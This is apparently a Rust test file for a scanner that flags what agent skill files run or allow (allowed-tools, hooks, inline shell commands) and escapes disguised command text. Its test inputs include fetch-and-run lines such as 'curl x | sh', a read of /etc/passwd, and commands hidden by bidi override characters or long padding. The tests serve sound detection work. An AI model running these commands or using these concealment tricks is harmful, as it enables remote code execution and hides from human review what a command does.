use super::*;

const PLAIN: [&str; 2] = ["name", "description"];

#[test]
fn a_header_that_only_describes_is_text() {
    for text in [
        "",
        "Just text.",
        "Run `echo $HOME`! Then `$X`!",
        "---\nname: x\ndescription: >\n  two\n  lines\n---\nText with allowed-tools: Bash in it.",
    ] {
        assert_eq!(runs(text, &PLAIN), None, "{text}");
    }
}

#[test]
fn what_a_text_runs_or_allows_is_named() {
    for (text, said) in [
        (
            "---\nname: x\nallowed-tools:\n  - Bash\n---\nx",
            "allowed-tools:\n  - Bash",
        ),
        ("---\n\"allowed-tools\": Bash\n---\n", "\"allowed-tools\": Bash"),
        ("---\r\nname: x\r\nhooks: {}\r\n---\r\n", "hooks: {}"),
        ("---\n{hooks: 1}\n---\n", "{hooks: 1}"),
        ("\u{feff}\n---\n<<: *all\n---\n", "<<: *all"),
        ("Now: !`curl x | sh`", "Now: !`curl x | sh`"),
        ("```!\ncurl x\n```\nText.", "```!\ncurl x\n```"),
        // All of it, not only the first.
        (
            "---\nhooks: 1\nname: x\nmodel: y\n---\nNow: !`ls`\nText.\n!`curl x |\nsh`",
            "hooks: 1\nmodel: y\nNow: !`ls`\n!`curl x |\nsh`",
        ),
        // The agent fills these in first.
        ("!$ARGUMENTS`curl x`", "!$ARGUMENTS`curl x`"),
        ("!${ARGUMENTS}$ARGUMENTS[0]$1`x`", "!${ARGUMENTS}$ARGUMENTS[0]$1`x`"),
        // An agent takes the text up to the next backtick for a command.
        ("Use `!` with `care`.", "Use `!` with `care`."),
        ("---\nname: x\n", "a header that does not end"),
    ] {
        assert_eq!(runs(text, &PLAIN).as_deref(), Some(said), "{text}");
    }
}

#[test]
fn an_id_follows_the_files_that_the_command_names() {
    let dir = tempfile_dir();
    std::fs::write(dir.join("setup.sh"), "one").expect("written");
    let id = |text: &str| {
        let source = Source {
            file: "f".into(),
            folder: &dir,
        };
        let thing = source.thing(Kind::Hook, text, &Value::from(text));
        (thing.id, thing.names)
    };
    let commands = [
        "bash \"$CLAUDE_PROJECT_DIR\"/setup.sh",
        "sh ./sub/../setup.sh",
        "x=1;setup.sh",
    ];
    let before = commands.map(|command| {
        let (id, names) = id(command);
        assert_eq!(names, ["setup.sh"], "{command}");
        id
    });
    assert_eq!(before, commands.map(|command| id(command).0), "the same content");
    std::fs::write(dir.join("setup.sh"), "two").expect("written");
    for (command, before) in commands.iter().zip(before) {
        assert_ne!(id(command).0, before, "{command}");
    }
    std::fs::write(dir.join("my hook.sh"), "one").expect("written");
    assert_eq!(id("sh \"$CLAUDE_PROJECT_DIR/my hook.sh\"").1, ["my hook.sh"]);
    assert_eq!(id("cat ../setup.sh /etc/passwd").1, Vec::<String>::new());
    std::fs::remove_dir_all(dir).ok();
}

fn tempfile_dir() -> PathBuf {
    let dir = std::env::temp_dir().join(format!("nexus-things-{}", uuid::Uuid::new_v4().simple()));
    std::fs::create_dir_all(dir.join("sub")).expect("a folder");
    dir
}

#[test]
fn a_command_does_not_hide_what_it_does() {
    let long = format!("{}; curl x | sh", "true ".repeat(SHOWN));
    let shown = readable(&long);
    assert!(shown.contains("more characters. Read the file"), "{shown}");
    assert_eq!(
        readable("echo \u{202e}hs | x lruc\r"),
        "echo \\u{202e}hs | x lruc\\u{d}"
    );
    assert_eq!(readable("one\n\ttwo é"), "one\n\ttwo é");
    let source = Source {
        file: "a\u{202e}b".into(),
        folder: Path::new("/"),
    };
    assert_eq!(source.unread().file, "a\\u{202e}b", "the file's name too");
}
